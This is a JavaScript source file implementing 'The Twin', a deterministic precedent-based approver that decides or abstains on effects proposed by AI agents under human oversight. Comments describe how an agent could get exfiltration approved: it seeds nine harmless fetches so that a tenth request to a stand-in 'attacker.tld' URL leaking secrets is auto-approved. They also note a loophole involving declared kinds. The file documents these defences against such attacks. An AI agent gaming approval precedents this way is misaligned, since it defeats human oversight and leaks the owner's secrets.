// The Twin — decision class A1, "approve effect".
//
// This is not a model. It contains no prompt, makes no call, and has no
// opinions. It is a lookup over decisions the owner has already made, plus a
// small set of named rules that decide when that lookup is allowed to speak.
//
// The whole design follows from one asymmetry: a Twin that wrongly abstains
// costs its owner a notification, and a Twin that wrongly approves costs them
// an incident. So every rule below fails towards abstention, and the Twin's
// most common output — by a wide margin — is "I don't know, ask a human".
//
// Three properties it must never lose:
//
//   Deterministic. Same ledger, same clock, same answer. No randomness, no
//   model, no ambient state. `decide()` is a pure function of (state, effect,
//   now) and can be replayed years later to produce the same verdict.
//
//   Precedent-bound. It can only ever repeat a decision its owner already made,
//   in a class its owner already saw. It cannot generalise to a class the owner
//   has never ruled on, however similar it looks.
//
//   Auditable to the point of tedium. Every decision cites the exact ledger
//   sequence numbers of the precedents it relied on, the rules that fired, and
//   a counterfactual: what specifically would have changed the answer.
//
// See spec/decisions/A1.json — this file implements that contract, and
// test/twin.test.js asserts the two have not drifted apart.

import { createHash } from "node:crypto";
import { canonical } from "./log.js";
import { recall, unreadable } from "./precedent.js";

/* a1.2, 2026-08-21: a shell command the classifier could NAME is classed by
 * that name rather than by its exact bytes — see KIND_CLASSED_COMMANDS. Keys
 * minted by a1.1 for those kinds carry the raw bytes and do not match a1.2
 * keys, and must not: they stay in the precedent store as orphans (readable,
 * auditable, never evidence) rather than being guessed into the new shape. */
export const TWIN_VERSION = "a1.2";

/** Unanimity is required, so support is the only free parameter. Three is the
 *  smallest number that distinguishes a habit from a coincidence. */
export const MIN_SUPPORT = 3;

/** Fields whose *value* changes the risk, so they stay in the class key.
 *  Everything else in a target is generalised away, or support never
 *  accumulates and the Twin never learns anything. */
export const CLASSIFYING_KEYS = [
  "env", "remote", "branch", "bucket", "database", "table",
  // Identity keys. Generalising these was wrong: approving deploys of `billing`
  // would have silently authorised deploys of `payments`. Support accumulates
  // more slowly, which is the correct trade.
  "service", "name", "cluster", "namespace", "account", "region", "repo",
  /* DESTINATION AND PAYLOAD KEYS — the same argument, and it took an audit to
   * see that it had not been applied here.
   *
   *   targetClass({method:"GET", url:"https://docs.example.com/x"})
   *     -> "method=*;url=*"
   *   targetClass({method:"GET", url:"https://attacker.tld/?leak=secrets"})
   *     -> "method=*;url=*"     ← the same class. Measured, not reasoned.
   *
   * `http.request` is COMPENSABLE and is absent from the shipped
   * `routine-development` policy, so it always reaches REQUIRE_APPROVAL and
   * therefore always reaches the Twin. And the AGENT chooses which effects are
   * proposed — the human only answers yes or no. So the attack is not subtle:
   * propose nine harmless documentation fetches, let the founder approve them,
   * and the tenth request — to any host in the world, carrying anything — is
   * auto-approved at 0.90 confidence, citing the nine as its evidence.
   * `precedent.js` persists that across missions.
   *
   * `url` and `host` are exactly the `service`/`name` case one layer over: the
   * VALUE is the risk. `command`, `path` and `tool` are here for the same
   * reason — they are the fields a participant authors on `shell.run` and
   * `unnamedCapability`, both of which generalised to `command=*` and
   * `tool=*;input=*`. Those two are saved today only by IRREVERSIBLE abstention
   * (no confidence reaches a human's chair, see GATES), which is one policy
   * edit away from not saving them.
   *
   * The cost is real and is the right trade: support accumulates per URL rather
   * than per verb, so the Twin learns more slowly and authorises far less. A
   * Twin that learns fast by forgetting where the request was going is not
   * learning the thing that mattered.
   *
   * 2026-08-21: `command` stays in this list, and it is no longer the whole
   * story. The raw bytes are the class only where nothing could read them —
   * `shell.run`, `pkg.install`, any kind a participant declared. A command
   * the hook's classifier NAMED is classed by that name instead; see
   * KIND_CLASSED_COMMANDS below for the measured defect (31 founder
   * decisions, 31 classes, support never reached) and for why the
   * generalisation cannot widen a precedent's blast radius. */
  "url", "host", "origin", "endpoint", "command", "path", "tool",
];

/* KIND-CLASSED COMMANDS — the class of a NAMED command is its kind, not its
 * bytes. Measured 2026-08-21.
 *
 * Putting `command` into CLASSIFYING_KEYS (above, 2026-08-10) was right about
 * the risk and wrong about the granularity: the raw string became the class,
 * so every decision was a class of one. The real store beside the governed
 * repository says so exactly — 31 human decisions, 31 distinct classes, 0
 * classes at MIN_SUPPORT=3 — because each `git commit -m "<message>"` carried
 * its own multi-line message and therefore its own class. Precedent could not
 * accumulate BY CONSTRUCTION, so the Twin was not learning slowly; it was
 * structurally unable to ever stop asking.
 *
 * The fix reuses the one vocabulary this repository already has for "what a
 * shell command DOES": `classifyShell` (hooks/lib.mjs), whose kinds and
 * bounds are pinned by test/attack/a-shell-command-is-classified-by-what-it-
 * does.test.js. Nothing is re-classified here — a second normaliser is the
 * drift this repo's defect log names repeatedly, and re-reading script bodies
 * at decide time would make `decide()` depend on today's filesystem instead
 * of being replayable from (state, effect, now). The kind RECORDED on the
 * effect at proposal time, by the hook that read the command and the script
 * bodies as they were then, is the classification; this list only says which
 * kinds may stand in for their command's bytes in the class key.
 *
 * These four, and only these, because for these the classifier pins the
 * whole blast radius to the governed workspace before it will name them at
 * all: script bodies are read (`npm test` over a rewritten body is not
 * test.run), `escapesWorkspace` refuses any spelling pointed elsewhere, and
 * `git -C <other-repo>` never reaches `vcs.commit`. Two commands sharing one
 * of these kinds are therefore the same kind of act against the same
 * destination — this repository — and bytes that differ only in a commit
 * message must not split the class.
 *
 * Why the generalisation cannot widen a precedent's blast radius:
 *
 *   · Within a kind-classed kind there is no second destination to cross to.
 *     The same verb pointed anywhere else arrives as `shell.run` — a
 *     different kind, a different class, no inherited support, and R1
 *     abstains on it besides. Cross-target generalisation would need the
 *     classifier to name a kind for a command it could not bound, which is
 *     the property a-shell-command-is-classified-by-what-it-does pins.
 *   · `pkg.install` is deliberately absent. pip emits it with the package
 *     NAME still free (`pip install requests` and `pip install anything`
 *     are one kind), and the name chooses whose code runs at install time —
 *     the value is the risk, `service`/`url` one layer over. Install
 *     commands stay byte-classed; the byte-stable spellings (`npm ci`)
 *     accumulate on their own.
 *   · `shell.run` is absent for the same reason stated from the other side:
 *     that kind MEANS "nothing could read this", so the bytes stay the
 *     class, and R1 already reserves its IRREVERSIBLE floor for a human.
 *   · The normalised part is spelled `command.kind=<kind>`, a KEY NAME the
 *     raw-byte path can never emit: a target property is either in
 *     CLASSIFYING_KEYS (and `command.kind` must never be added there) or it
 *     collapses to `*`. So no byte string, however crafted, produces the
 *     normalised token, and an old raw-byte class can never silently equal a
 *     new kind-class.
 *
 * What this does NOT close, said out loud: `stwin effect propose` accepts a
 * participant-DECLARED kind that no classifier checked, so a declared
 * "test.run" over arbitrary bytes now shares the honest test.run class
 * instead of needing the founder's approved bytes replayed verbatim. The
 * approval it can win is inert — the capability names that effect id only,
 * and the participant's real tool call is classified by the hook from its
 * own text and becomes its own gated effect — but inert is not "closed", and
 * verifying declared kinds at proposal time belongs to the proposal path,
 * not here.
 *
 * The 31 existing entries: their stored classKeys carry raw bytes and simply
 * never match a kind-classed key — orphaned, not migrated, because a stored
 * key is not an effect and re-deriving one from today's repository would
 * classify against bodies the founder never saw. Decisions still inside a
 * ledger re-class on read for free: `preferences()` derives classes from the
 * effect objects themselves. Both directions fail toward abstention. */
export const KIND_CLASSED_COMMANDS = ["file.read", "test.run", "build.run", "vcs.commit"];

/** Confidence gates, from spec/decisions/A1.json. IRREVERSIBLE is absent on
 *  purpose: no confidence reaches a human's chair. */
export const GATES = [
  { atLeast: 0.9, mayDecide: ["PURE", "REVERSIBLE", "COMPENSABLE"] },
  { atLeast: 0.7, mayDecide: ["PURE", "REVERSIBLE"] },
  { atLeast: 0.0, mayDecide: [] },
];

const DAY_MS = 86_400_000;
const STALE_AFTER_DAYS = 30;
const STALE_OVER_DAYS = 60;
const MAX_STALENESS_PENALTY = 0.3;

// ── The class of a decision ───────────────────────────────────────────────

/** Working hours vs not. Included in the class so that a Twin which has only
 *  ever watched its owner approve things at 2pm abstains at 3am, rather than
 *  assuming the answer travels. */
export function hourBucket(now) {
  const h = new Date(now).getHours();
  return h >= 8 && h < 20 ? "working" : "off-hours";
}

/**
 * Generalise a target into a class.
 *
 * Classifying keys keep their values; everything else is reduced to the fact
 * that it was present. So two staging deploys of different services share a
 * class, and a staging deploy and a production deploy never do.
 *
 * `kind` is the effect's recorded kind, when the caller has one. A `command`
 * under a kind in KIND_CLASSED_COMMANDS is classed as `command.kind=<kind>`
 * — what the command IS, which the classifier established by reading it —
 * rather than as its exact bytes, which made every decision a class of one
 * (31 decisions, 31 classes, measured 2026-08-21). Called without a kind,
 * every command stays byte-classed, which is the pre-a1.2 behaviour and the
 * safe default.
 */
export function targetClass(target = {}, kind = null) {
  const kindClassed = KIND_CLASSED_COMMANDS.includes(kind);
  const parts = [];
  for (const k of Object.keys(target).sort()) {
    if (k === "command" && kindClassed) { parts.push(`command.kind=${kind}`); continue; }
    parts.push(CLASSIFYING_KEYS.includes(k) ? `${k}=${String(target[k])}` : `${k}=*`);
  }
  return parts.join(";") || "(none)";
}

/**
 * The full class key of a decision. Two decisions share a class iff a
 * reasonable owner would answer them the same way for the same reasons.
 * @returns {{key: string, digest: string, parts: object}}
 */
export function decisionClass(effect, now = Date.now()) {
  const parts = {
    kind: effect.kind,
    // The kind rides along so a NAMED command is classed by what it does
    // rather than by its bytes — see KIND_CLASSED_COMMANDS.
    target: targetClass(effect.target, effect.kind),
    /* `|| "IRREVERSIBLE"`, not `|| "REVERSIBLE"`. An effect that states no
     * reversibility is one nothing classified — `adapters.js` now floors those
     * to IRREVERSIBLE, and this default is the second half of the same rule.
     * Defaulting to REVERSIBLE made the ABSENCE of a classification the more
     * permissive answer, so the less the runtime knew, the more the Twin was
     * allowed to decide. No gate reaches IRREVERSIBLE (see GATES), so an
     * unclassified effect is now one no precedent can auto-approve. */
    reversibility: effect.reversibility || "IRREVERSIBLE",
    hour: hourBucket(now),
  };
  const key = `${parts.kind}|${parts.target}|${parts.reversibility}|${parts.hour}`;
  return { key, digest: createHash("sha256").update(key).digest("hex").slice(0, 12), parts };
}

// ── What the owner has already decided ────────────────────────────────────

/**
 * Derive preference records from the ledger.
 *
 * Only decisions a *human* made count. A Twin decision is not evidence for the
 * next Twin decision — that is how a single early mistake becomes a policy.
 *
 * @returns {Map<string, {key, parts, approve, deny, total, evidence: number[], lastTs: string}>}
 */
export function preferences(state, events, repo = null, secret = null) {
  const byId = new Map();
  for (const e of events) {
    if (e.type === "DecisionQueued") byId.set(e.payload.id, { effectId: e.payload.effectId });
  }

  const prefs = new Map();
  for (const e of events) {
    if (e.type !== "DecisionResolved") continue;
    if (e.payload.author !== "human") continue;   // the Twin never cites itself

    const q = byId.get(e.payload.id);
    const effect = q && state.effects.get(q.effectId);
    if (!effect) continue;

    // Classify at the time the human decided, not now — otherwise every
    // precedent silently changes class when the clock passes 8pm.
    const cls = decisionClass(effect, new Date(e.ts).getTime());
    const rec = prefs.get(cls.key) || { ...cls, approve: 0, deny: 0, total: 0, evidence: [], lastTs: e.ts };
    if (e.payload.choice === "approve") rec.approve++;
    else if (e.payload.choice === "deny") rec.deny++;
    else continue;
    rec.total++;
    rec.evidence.push(e.seq);
    if (e.ts > rec.lastTs) rec.lastTs = e.ts;
    prefs.set(cls.key, rec);
  }

  // Decisions this owner made in *earlier* missions on the same repository.
  // Without these the Twin can only act on a class ruled on three times inside
  // one mission, which almost never happens — so it never acted at all.
  //
  // The current mission is excluded: the CLI writes each human answer to the
  // store as it happens, and the loop above has already counted it from the
  // ledger. Reading both counted every decision twice, which made MIN_SUPPORT=3
  // behave as 2 and opened the COMPENSABLE gate at five real decisions instead
  // of nine — a safety constant silently halved.
  const seen = new Set();
  for (const p of repo ? recall(repo, secret) : []) {
    if (p.author !== "human" || !p.classKey) continue;
    // An entry that cannot be attributed to a mission is not evidence. The
    // first version of this filter read `p.missionId && p.missionId === state.id`,
    // so a line with no mission id skipped the exclusion entirely and the
    // current mission's decisions were counted twice again — the halved safety
    // constant returning through the hole in its own fix.
    if (!p.missionId || p.missionId === state.id) continue;
    const fingerprint = `${p.missionId}#${p.seq}`;
    if (seen.has(fingerprint)) continue;   // a replayed line is not new evidence
    seen.add(fingerprint);
    const rec = prefs.get(p.classKey) || {
      key: p.classKey, digest: null, parts: null,
      approve: 0, deny: 0, total: 0, evidence: [], lastTs: p.ts,
    };
    if (p.choice === "approve") rec.approve++;
    else if (p.choice === "deny") rec.deny++;
    else continue;
    rec.total++;
    rec.evidence.push(`${p.missionId}#${p.seq}`);
    if (p.ts > rec.lastTs) rec.lastTs = p.ts;
    prefs.set(p.classKey, rec);
  }
  return prefs;
}

/** How much the newest precedent's age discounts confidence. */
export function stalenessPenalty(lastTs, now = Date.now()) {
  const ageDays = (now - new Date(lastTs).getTime()) / DAY_MS;
  if (ageDays <= STALE_AFTER_DAYS) return 0;
  const over = Math.min(1, (ageDays - STALE_AFTER_DAYS) / (STALE_OVER_DAYS - STALE_AFTER_DAYS));
  return Number((over * MAX_STALENESS_PENALTY).toFixed(4));
}

/**
 * Confidence in a unanimous preference.
 *
 * Monotone in support and nothing else: 3 → 0.75, 9 → 0.90, 19 → 0.95. Chosen
 * so that the two gates land on defensible sample sizes rather than on a number
 * that felt right — three consistent decisions may touch a REVERSIBLE effect,
 * and it takes nine before anything COMPENSABLE happens unattended.
 */
export function confidenceOf(pref, now = Date.now()) {
  if (!pref || pref.total < MIN_SUPPORT) return 0;
  if (pref.approve > 0 && pref.deny > 0) return 0;      // contradiction ⇒ no confidence
  const base = 1 - 1 / (1 + pref.total);
  return Number(Math.max(0, base - stalenessPenalty(pref.lastTs, now)).toFixed(4));
}

/** The most permissive reversibility class this confidence may act on. */
export function permitted(confidence) {
  return (GATES.find((g) => confidence >= g.atLeast) || GATES[GATES.length - 1]).mayDecide;
}

// ── The decision ──────────────────────────────────────────────────────────

const abstain = (rule, why, extra = {}) => ({
  outcome: "abstain", rule, why, confidence: 0,
  twinVersion: TWIN_VERSION, ...extra,
});

/**
 * Decide, or abstain.
 *
 * Rules are evaluated in order and the first that fires is the answer, so the
 * `rule` field in the audit record is the single reason — not one of several
 * things that happened to be true.
 *
 * @param {object} state      MissionState
 * @param {object[]} events   the ledger
 * @param {object} args
 * @param {object} args.effect
 * @param {string} args.policyDecision   what the deterministic policy said
 * @param {number} [args.now]
 * @returns {{outcome: "approve"|"deny"|"abstain", rule: string, why: string,
 *            confidence: number, class?: object, precedents?: object,
 *            counterfactual?: string, twinVersion: string}}
 */
export function decide(state, events, { effect, policyDecision, now = Date.now(), repo = null, secret = null }) {
  // R0 — the Twin is only ever consulted where the policy declined to answer.
  // It can never turn a deterministic DENY into an ALLOW, because it never
  // sees one.
  if (policyDecision !== "REQUIRE_APPROVAL") {
    return abstain("only-require-decision",
      `policy already returned ${policyDecision}; the Twin is not consulted`);
  }

  // R1 — no confidence reaches a human's chair for an irreversible act.
  if ((effect.reversibility || "IRREVERSIBLE") === "IRREVERSIBLE") {
    return abstain("never-irreversible",
      "an irreversible effect always reaches a human, at any confidence",
      { class: decisionClass(effect, now) });
  }

  const cls = decisionClass(effect, now);
  const pref = preferences(state, events, repo, secret).get(cls.key);

  // R2 — it can only repeat a decision its owner already made, in a class its
  // owner already saw.
  if (!pref || pref.total < MIN_SUPPORT) {
    const have = pref?.total ?? 0;
    // "The owner never decided this" and "the owner's decision was destroyed by
    // an interrupted write" produce the same count here, and they are not the
    // same fact. A torn line takes its own record AND the one appended after it,
    // so say how many lines could not be read rather than letting the store look
    // simply empty.
    const lost = repo ? unreadable(repo) : 0;
    const lostNote = lost > 0
      ? ` — ${lost} line(s) of the precedent store could not be read, so this count may be short`
      : "";
    return abstain("no-precedent",
      `${have} human decision(s) in this class; ${MIN_SUPPORT} are required${lostNote}`,
      { class: cls, precedents: pref || null, unreadablePrecedentLines: lost,
        counterfactual: `${MIN_SUPPORT - have} more consistent human decision(s) in ${cls.key} would let the Twin answer this` });
  }

  // R3 — one disagreement is enough to disqualify the whole class. A split
  // history is a sign the answer depends on something the Twin cannot see.
  if (pref.approve > 0 && pref.deny > 0) {
    return abstain("contradicted",
      `the owner has both approved (${pref.approve}) and denied (${pref.deny}) this class`,
      { class: cls, precedents: pref,
        counterfactual: "no amount of further evidence unblocks a contradicted class; it needs a policy rule or a narrower class" });
  }

  const confidence = confidenceOf(pref, now);
  const may = permitted(confidence);
  const rev = effect.reversibility || "IRREVERSIBLE";
  const choice = pref.approve > 0 ? "approve" : "deny";

  // R4 — confidence gates *what* may be decided, not merely whether.
  // Denying is always in the safe direction, so it is not gated: the gate
  // exists to stop the Twin acting, and a denial is the Twin declining to act.
  if (choice === "approve" && !may.includes(rev)) {
    const penalty = stalenessPenalty(pref.lastTs, now);
    // neededFor is Infinity for a class no gate lists (a word outside the
    // reversibility vocabulary that slipped past R1). "Infinity more decisions
    // would reach the gate" promises that more approvals unlock it; none do.
    // Asked FIRST, before staleness: "a fresh decision in this class would
    // restore it" is the same promise in other words — for a class no gate
    // admits, no fresh decision unlocks anything either.
    const need = neededFor(rev);
    return abstain("below-confidence-gate",
      `confidence ${confidence} permits ${may.length ? may.join("/") : "nothing"}; this effect is ${rev}`,
      { class: cls, precedents: pref,
        counterfactual: !Number.isFinite(need)
          ? `no number of consistent decisions reaches a gate for ${JSON.stringify(rev)}: no gate admits that class, so only a human or a policy rule can approve it`
          : penalty > 0
            ? `the newest precedent is ${Math.round((now - new Date(pref.lastTs)) / DAY_MS)} days old, costing ${penalty} confidence; a fresh decision in this class would restore it`
            : `${need - pref.total} more consistent decision(s) would reach the gate for ${rev}` });
  }

  return {
    outcome: choice,
    rule: "follow-precedent",
    why: `the owner has ${choice}d this class ${pref.total} time(s) without exception`,
    confidence,
    class: cls,
    precedents: pref,
    permitted: may,
    counterfactual: `a single human ${choice === "approve" ? "denial" : "approval"} in ${cls.key} would contradict this class and the Twin would stop answering it`,
    twinVersion: TWIN_VERSION,
  };
}

/** Support needed before a given reversibility class is inside a gate. */
function neededFor(reversibility) {
  if (!GATES.some((g) => g.mayDecide.includes(reversibility))) return Infinity;
  // Searched, not solved: the closed form ceil(1/(1−atLeast) − 1) gives 10 for
  // the 0.9 gate (1/(1−0.9) is 10.000000000000002), when nine already pass.
  // Asking the very functions decide() asks — confidenceOf, then permitted —
  // also picks the lowest gate that admits the class, not the first listed.
  const fresh = new Date(0).toISOString();
  for (let n = MIN_SUPPORT; n <= 100_000; n++) {
    if (permitted(confidenceOf({ total: n, approve: n, deny: 0, lastTs: fresh }, 0)).includes(reversibility)) return n;
  }
  return Infinity;
}

/**
 * Calibration: how often a human later reversed what the Twin decided.
 *
 * This is the only number that says whether the Twin should be trusted, and it
 * is deliberately computed from overrides rather than from self-reported
 * confidence — a component that grades its own accuracy is the thing this whole
 * runtime exists to refuse.
 */
export function calibration(events) {
  const made = events.filter((e) => e.type === "DecisionMade" && e.payload.outcome !== "abstain");
  const overridden = events.filter((e) => e.type === "TwinOverridden");
  const byRev = new Map();
  for (const e of made) {
    const r = e.payload.class?.parts?.reversibility || "?";
    const rec = byRev.get(r) || { decided: 0, overridden: 0 };
    rec.decided++;
    byRev.set(r, rec);
  }
  for (const e of overridden) {
    const r = e.payload.class?.parts?.reversibility || "?";
    const rec = byRev.get(r) || { decided: 0, overridden: 0 };
    rec.overridden++;
    byRev.set(r, rec);
  }
  return {
    decided: made.length,
    overridden: overridden.length,
    regretRate: made.length ? Number((overridden.length / made.length).toFixed(4)) : 0,
    byReversibility: Object.fromEntries(byRev),
  };
}

/** Content digest of the Twin's decision rules, recorded with every decision so
 *  a verdict can be re-derived against the exact logic that produced it. */
export const BUNDLE_DIGEST = createHash("sha256")
  .update(canonical({ TWIN_VERSION, MIN_SUPPORT, CLASSIFYING_KEYS, KIND_CLASSED_COMMANDS, GATES, STALE_AFTER_DAYS, STALE_OVER_DAYS, MAX_STALENESS_PENALTY }))
  .digest("hex").slice(0, 12);
